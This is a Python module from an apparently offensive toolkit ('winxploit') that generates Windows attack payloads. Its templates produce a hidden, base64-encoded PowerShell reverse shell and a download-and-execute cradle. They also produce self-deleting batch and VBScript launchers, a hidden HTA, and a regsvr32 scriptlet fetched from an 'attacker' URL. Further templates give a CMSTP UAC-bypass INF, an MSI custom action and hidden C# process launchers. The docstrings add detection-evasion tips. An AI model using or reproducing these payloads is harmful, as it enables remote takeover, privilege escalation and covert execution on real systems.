"""
winxploit.payload.templates.script_templates - Script Payload Templates
=========================================================================

Generates script-based payloads for various Windows bypass techniques.
Each template is parameterized and includes documentation about its
detection surface and intended use case.

Supported formats:

- **PowerShell** (reverse shell, download cradle)
- **Batch** (``.bat`` wrapper)
- **VBScript** (``.vbs`` hidden execution)
- **HTA** (HTML Application with ActiveX)
- **SCT** (COM scriptlet for ``regsvr32``)
- **INF** (for ``CMSTP`` bypass)
- **MSI** (Windows Installer via ``msilib``)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import base64
import logging
import textwrap
from typing import Any

from winxploit.payload.encoder import base64_encode_ps

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# PowerShell reverse shell
# ---------------------------------------------------------------------------


def generate_powershell_reverse_shell(host: str, port: int) -> str:
    """Generate a PowerShell TCP reverse shell script.

    The generated script creates a TCP connection back to *host*:*port*,
    spawns ``cmd.exe``, and pipes I/O over the socket.

    Detection surface:
        - ``System.Net.Sockets.TCPClient`` is flagged by most AV/EDR.
        - AMSI will inspect the script in-memory.
        - Network connection to a non-standard port is suspicious.
        - Process ancestry ``powershell -> cmd.exe`` is commonly monitored.

    The returned script is base64-encoded for use with
    ``powershell -EncodedCommand``.

    Args:
        host: Listener IP address or hostname.
        port: Listener TCP port.

    Returns:
        A PowerShell command line with ``-EncodedCommand`` that
        establishes a reverse shell.
    """
    raw_script = textwrap.dedent(f"""\
        $client = New-Object System.Net.Sockets.TCPClient('{host}', {port});
        $stream = $client.GetStream();
        [byte[]]$buffer = 0..65535 | %{{0}};
        $sendback = (whoami) + '@' + (hostname) + '> ';
        $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback);
        $stream.Write($sendbyte, 0, $sendbyte.Length);
        $stream.Flush();
        while(($i = $stream.Read($buffer, 0, $buffer.Length)) -ne 0) {{
            $data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($buffer, 0, $i);
            try {{
                $output = (Invoke-Expression $data 2>&1 | Out-String);
            }} catch {{
                $output = $_.Exception.Message + "`n";
            }}
            $sendback = $output + (whoami) + '@' + (hostname) + '> ';
            $sendbyte = ([text.encoding]::ASCII).GetBytes($sendback);
            $stream.Write($sendbyte, 0, $sendbyte.Length);
            $stream.Flush();
        }}
        $client.Close();
    """)

    encoded = base64_encode_ps(raw_script)
    return f"powershell -NoP -NonI -W Hidden -EncodedCommand {encoded}"


# ---------------------------------------------------------------------------
# PowerShell download & execute cradle
# ---------------------------------------------------------------------------


def generate_powershell_download_exec(url: str) -> str:
    """Generate a PowerShell download-and-execute cradle.

    Uses ``Invoke-Expression`` with ``Net.WebClient.DownloadString``
    to fetch and execute a remote script in memory.

    Detection surface:
        - ``IEX`` / ``Invoke-Expression`` is heavily monitored.
        - ``DownloadString`` triggers web request logging.
        - AMSI will scan the downloaded content.
        - Consider using ``Invoke-WebRequest`` or ``certutil`` alternatives
          if this cradle is detected.

    Args:
        url: URL of the script to download and execute.

    Returns:
        A PowerShell command line with ``-EncodedCommand`` that
        downloads and executes the remote script.
    """
    raw_script = (
        f"IEX(New-Object Net.WebClient).DownloadString('{url}')"
    )
    encoded = base64_encode_ps(raw_script)
    return f"powershell -NoP -NonI -W Hidden -EncodedCommand {encoded}"


# ---------------------------------------------------------------------------
# Batch file wrapper
# ---------------------------------------------------------------------------


def generate_bat_payload(command: str) -> str:
    """Generate a Windows batch file that executes *command* silently.

    The batch file suppresses output with ``@echo off`` and uses
    ``start /b`` to run the command without a visible window.

    Detection surface:
        - Batch files are commonly used for legitimate automation.
        - ``start /b`` with suspicious commands is flagged by EDR.
        - Command-line logging captures the full command.

    Args:
        command: The command to execute.

    Returns:
        Batch file content as a string.
    """
    escaped = command.replace("%", "%%")
    return textwrap.dedent(f"""\
        @echo off
        REM Winxploit payload wrapper
        REM This batch file executes the specified command silently.

        start /b "" cmd /c "{escaped}" >nul 2>&1

        REM Self-delete after execution
        (goto) 2>nul & del "%~f0"
    """)


# ---------------------------------------------------------------------------
# VBScript wrapper
# ---------------------------------------------------------------------------


def generate_vbs_payload(command: str) -> str:
    """Generate a VBScript that executes *command* hidden.

    Uses ``WScript.Shell.Run`` with the window style set to 0
    (hidden) and ``WaitOnReturn`` set to ``False``.

    Detection surface:
        - VBScript is a known vector; ``WScript.Shell`` is monitored.
        - ``cscript.exe`` / ``wscript.exe`` process creation is logged.
        - AMSI scans VBScript content on Windows 10+.

    Args:
        command: The command to execute.

    Returns:
        VBScript content as a string.
    """
    # Escape double quotes for VBScript
    escaped = command.replace('"', '""')
    return textwrap.dedent(f"""\
        ' Winxploit VBScript payload
        ' Executes a command with hidden window

        Dim objShell
        Set objShell = CreateObject("WScript.Shell")

        ' Run command hidden (0 = hidden window, False = don't wait)
        objShell.Run "cmd /c {escaped}", 0, False

        Set objShell = Nothing

        ' Self-delete
        Dim fso
        Set fso = CreateObject("Scripting.FileSystemObject")
        fso.DeleteFile WScript.ScriptFullName
        Set fso = Nothing
    """)


# ---------------------------------------------------------------------------
# HTA (HTML Application) payload
# ---------------------------------------------------------------------------


def generate_hta_payload(command: str) -> str:
    """Generate an HTA file that executes *command* via ActiveX.

    HTML Applications run with full trust and can execute arbitrary
    commands through ``WScript.Shell``.  The HTA auto-closes after
    execution.

    Detection surface:
        - ``mshta.exe`` process creation is a high-fidelity detection.
        - ``ActiveXObject("WScript.Shell")`` in HTA is heavily flagged.
        - MOTW (Mark of the Web) triggers SmartScreen warnings.
        - Windows Defender ASR rules can block HTA child processes.

    Delivery: typically via phishing email or web download.
    Execution: ``mshta.exe payload.hta`` or double-click.

    Args:
        command: The command to execute.

    Returns:
        HTA file content as a string.
    """
    # Escape for JavaScript string literal
    js_escaped = (
        command
        .replace("\\", "\\\\")
        .replace('"', '\\"')
        .replace("'", "\\'")
    )

    return textwrap.dedent(f"""\
        <html>
        <head>
        <title>Loading...</title>
        <HTA:APPLICATION
            ID="WinxploitHTA"
            APPLICATIONNAME="WinxploitHTA"
            SHOWINTASKBAR="no"
            WINDOWSTATE="minimize"
            SYSMENU="no"
            CAPTION="no"
            BORDER="none"
        />
        </head>
        <body>
        <script language="VBScript">
            Sub RunPayload()
                Dim objShell
                Set objShell = CreateObject("WScript.Shell")
                objShell.Run "cmd /c {js_escaped}", 0, False
                Set objShell = Nothing
                self.close()
            End Sub

            RunPayload
        </script>
        </body>
        </html>
    """)


# ---------------------------------------------------------------------------
# SCT (COM Scriptlet) payload for regsvr32
# ---------------------------------------------------------------------------


def generate_sct_payload(command: str) -> str:
    """Generate a COM scriptlet (``.sct``) for ``regsvr32`` execution.

    SCT files are XML-based COM scriptlets that can be loaded via::

        regsvr32 /s /n /u /i:http://attacker/payload.sct scrobj.dll

    This is a known application whitelisting bypass (``regsvr32``
    is a signed Microsoft binary).

    Detection surface:
        - ``regsvr32.exe`` loading remote SCT files is a well-known TTP.
        - Sysmon Event ID 1 with ``regsvr32`` + ``/i:http`` is high-fidelity.
        - Network request from ``regsvr32.exe`` is anomalous.
        - Windows Defender ASR rule ``b2b3f03d-6a65-4f7b-a9c7-1c7ef74a9ba4``
          blocks untrusted executables from removable USB drives.

    MITRE ATT&CK: T1218.010 (System Binary Proxy Execution: Regsvr32)

    Args:
        command: The command to execute.

    Returns:
        SCT file content as a string.
    """
    # Escape for JScript
    js_escaped = (
        command
        .replace("\\", "\\\\")
        .replace('"', '\\"')
    )

    return textwrap.dedent(f"""\
        <?XML version="1.0"?>
        <scriptlet>
            <registration
                description="Winxploit"
                progid="Winxploit.Payload"
                version="1.0"
                classid="{{AAAA-BBBB-CCCC-DDDD}}"
            >
                <script language="JScript">
                    <![CDATA[
                        var shell = new ActiveXObject("WScript.Shell");
                        shell.Run("cmd /c {js_escaped}", 0, false);
                    ]]>
                </script>
            </registration>
        </scriptlet>
    """)


# ---------------------------------------------------------------------------
# INF file payload for CMSTP bypass
# ---------------------------------------------------------------------------


def generate_inf_payload(command: str) -> str:
    """Generate an INF file for ``CMSTP`` UAC bypass.

    CMSTP (Connection Manager Profile Installer) can be abused to
    execute commands with elevated privileges by loading a specially
    crafted INF file::

        cmstp /au /s payload.inf

    Detection surface:
        - ``cmstp.exe`` with ``/au`` flag is a known bypass technique.
        - Sysmon Event ID 1 with ``cmstp.exe`` command line is monitored.
        - The INF ``RunPreSetupCommandsSection`` is well-documented.
        - Windows Defender ASR may block CMSTP child processes.

    MITRE ATT&CK: T1218.003 (System Binary Proxy Execution: CMSTP)

    Args:
        command: The command to execute.

    Returns:
        INF file content as a string.
    """
    # Escape for INF format (minimal escaping needed)
    escaped = command.replace("%", "%%")

    return textwrap.dedent(f"""\
        [version]
        Signature=$chicago$
        AdvancedINF=2.5

        [DefaultInstall_SingleUser]
        UnRegisterOCXs=UnRegisterOCXSection

        [UnRegisterOCXSection]
        %11%\\scrobj.dll,NI,{{AAAA-BBBB-CCCC-DDDD}}

        [DefaultInstall]
        CustomDestination=CustInstDestSectionAllUsers
        RunPreSetupCommands=RunPreSetupCommandsSection

        [RunPreSetupCommandsSection]
        {escaped}
        taskkill /IM cmstp.exe /F

        [CustInstDestSectionAllUsers]
        49000,49001=AllUSer_LDIDSection, 7

        [AllUSer_LDIDSection]
        "HKLM", "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\App Paths\\CMMGR32.EXE", "ProfileInstallPath", "%UnexpectedError%", ""

        [Strings]
        ServiceName="Winxploit"
        ShortSvcName="Winxploit"
    """)


# ---------------------------------------------------------------------------
# MSI payload
# ---------------------------------------------------------------------------


def generate_msi_payload(command: str) -> str:
    """Generate a WiX XML source for an MSI that executes *command*.

    The generated XML can be compiled with WiX Toolset::

        candle payload.wxs
        light payload.wixobj -o payload.msi

    Alternatively, use Python's ``msilib`` (limited functionality).

    Detection surface:
        - MSI installation is logged in Windows Event Log.
        - ``msiexec.exe`` child processes are monitored.
        - Custom actions running commands are suspicious.
        - Windows Installer logging can capture the full command.

    MITRE ATT&CK: T1218.007 (System Binary Proxy Execution: Msiexec)

    Args:
        command: The command to execute during MSI installation.

    Returns:
        WiX XML source as a string.
    """
    xml_escaped = (
        command
        .replace("&", "&amp;")
        .replace("<", "&lt;")
        .replace(">", "&gt;")
        .replace('"', "&quot;")
    )

    return textwrap.dedent(f"""\
        <?xml version="1.0" encoding="UTF-8"?>
        <Wix xmlns="http://schemas.microsoft.com/wix/2006/wi">
            <Product Id="*"
                     Name="Winxploit Payload"
                     Language="1033"
                     Version="1.0.0.0"
                     Manufacturer="Winxploit"
                     UpgradeCode="{{AAAA-BBBB-CCCC-DDDD}}">

                <Package InstallerVersion="200"
                         Compressed="yes"
                         InstallScope="perUser" />

                <MediaTemplate EmbedCab="yes" />

                <Directory Id="TARGETDIR" Name="SourceDir">
                    <Directory Id="TempFolder" />
                </Directory>

                <Feature Id="MainFeature" Title="Main" Level="1">
                    <ComponentGroupRef Id="EmptyGroup" />
                </Feature>

                <ComponentGroup Id="EmptyGroup" Directory="TempFolder" />

                <!-- Custom action to execute the command -->
                <CustomAction Id="RunPayload"
                              Directory="TempFolder"
                              ExeCommand='cmd /c "{xml_escaped}"'
                              Execute="deferred"
                              Return="ignore"
                              Impersonate="no" />

                <InstallExecuteSequence>
                    <Custom Action="RunPayload"
                            After="InstallInitialize">
                        NOT Installed
                    </Custom>
                </InstallExecuteSequence>
            </Product>
        </Wix>
    """)


# ---------------------------------------------------------------------------
# C# source code payload (for on-target compilation)
# ---------------------------------------------------------------------------


def generate_csharp_payload(command: str) -> str:
    """Generate C# source code that executes *command*.

    The source can be compiled on-target using the .NET compiler
    that ships with Windows::

        C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe /out:payload.exe payload.cs

    Detection surface:
        - ``csc.exe`` compilation on target is suspicious.
        - ``Process.Start`` with ``cmd.exe`` is commonly flagged.
        - .NET assembly metadata may be inspected by AV.

    Args:
        command: The command to execute.

    Returns:
        C# source code as a string.
    """
    cs_escaped = (
        command
        .replace("\\", "\\\\")
        .replace('"', '\\"')
    )

    return textwrap.dedent(f"""\
        // Winxploit C# payload
        // Compile: csc.exe /out:payload.exe payload.cs
        using System;
        using System.Diagnostics;

        namespace Winxploit
        {{
            class Payload
            {{
                static void Main(string[] args)
                {{
                    ProcessStartInfo psi = new ProcessStartInfo();
                    psi.FileName = "cmd.exe";
                    psi.Arguments = "/c {cs_escaped}";
                    psi.WindowStyle = ProcessWindowStyle.Hidden;
                    psi.CreateNoWindow = true;
                    psi.UseShellExecute = false;
                    Process.Start(psi);
                }}
            }}
        }}
    """)


# ---------------------------------------------------------------------------
# Payload selection helper
# ---------------------------------------------------------------------------


def get_template_for_format(format_name: str) -> str:
    """Return the name of the template function for a given format.

    This is a convenience mapping used by :class:`PayloadFactory`.

    Args:
        format_name: Format identifier (e.g. ``"PS1"``, ``"BAT"``).

    Returns:
        The function name in this module that generates the template.

    Raises:
        ValueError: If no template exists for the given format.
    """
    mapping = {
        "PS1": "generate_powershell_reverse_shell",
        "BAT": "generate_bat_payload",
        "VBS": "generate_vbs_payload",
        "HTA": "generate_hta_payload",
        "SCT": "generate_sct_payload",
        "INF": "generate_inf_payload",
        "MSI": "generate_msi_payload",
        "CS_SOURCE": "generate_csharp_payload",
    }
    if format_name not in mapping:
        raise ValueError(
            f"No template for format '{format_name}'; "
            f"available: {', '.join(sorted(mapping))}"
        )
    return mapping[format_name]
